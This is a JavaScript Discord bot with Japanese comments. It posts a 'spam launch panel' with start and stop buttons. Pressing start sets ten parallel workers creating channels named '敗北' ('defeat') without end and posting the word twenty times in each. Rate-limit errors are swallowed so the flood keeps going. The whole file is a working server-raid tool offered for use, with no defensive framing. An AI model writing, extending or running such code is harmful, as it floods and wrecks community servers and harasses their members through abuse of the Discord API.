const {
  Client, GatewayIntentBits, ChannelType,
  ActionRowBuilder, ButtonBuilder, ButtonStyle,
  EmbedBuilder,
} = require('discord.js');

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent,
  ],
});

const TOKEN = process.env.TOKEN || 'YOUR_BOT_TOKEN';
const CONCURRENCY = 10;   // 並列ワーカー数
const SPAM_COUNT = 20;    // 1chあたりの「敗北」連投数

client.once('ready', () => {
  console.log(`ログイン: ${client.user.tag}`);
});

client.on('messageCreate', async (message) => {
  if (message.author.bot) return;

  // !panel でボタン付きパネルを出す
  if (message.content === '!panel') {
    const embed = new EmbedBuilder()
      .setTitle('💀 スパム起動パネル')
      .setDescription('下のボタンを押すとスパムが開始されます')
      .setColor(0xff0000);

    const row = new ActionRowBuilder().addComponents(
      new ButtonBuilder()
        .setCustomId('start_spam')
        .setLabel('開始')
        .setStyle(ButtonStyle.Danger),
      new ButtonBuilder()
        .setCustomId('stop_spam')
        .setLabel('停止')
        .setStyle(ButtonStyle.Secondary),
    );

    await message.channel.send({ embeds: [embed], components: [row] });
  }
});

client.on('interactionCreate', async (interaction) => {
  if (!interaction.isButton()) return;

  const guild = interaction.guild;
  if (!guild) return;

  if (interaction.customId === 'start_spam') {
    await interaction.reply({ content: '🚀 スパム開始', ephemeral: true });

    // 既に動いていなければ開始
    if (running.has(guild.id)) return;
    running.add(guild.id);

    // 並列ワーカーを起動
    for (let i = 0; i < CONCURRENCY; i++) {
      spamWorker(guild, guild.id).catch(() => {});
    }
  }

  if (interaction.customId === 'stop_spam') {
    running.delete(guild.id);
    await interaction.reply({ content: '🛑 停止しました', ephemeral: true });
  }
});

const running = new Set();

async function spamWorker(guild, guildId) {
  while (running.has(guildId)) {
    try {
      const channel = await guild.channels.create({
        name: '敗北',
        type: ChannelType.GuildText,
      }).catch(() => null);

      if (!channel) { await sleep(1000); continue; }

      // 敗北を並列連投
      const sends = Array.from({ length: SPAM_COUNT }, () =>
        channel.send('敗北').catch(() => null)
      );
      await Promise.all(sends);

      console.log(`💥 作成: ${channel.id}`);
    } catch (err) {
      if (err.code !== 429) console.error(err.message);
      await sleep(500);
    }
  }
}

function sleep(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

client.login(TOKEN);
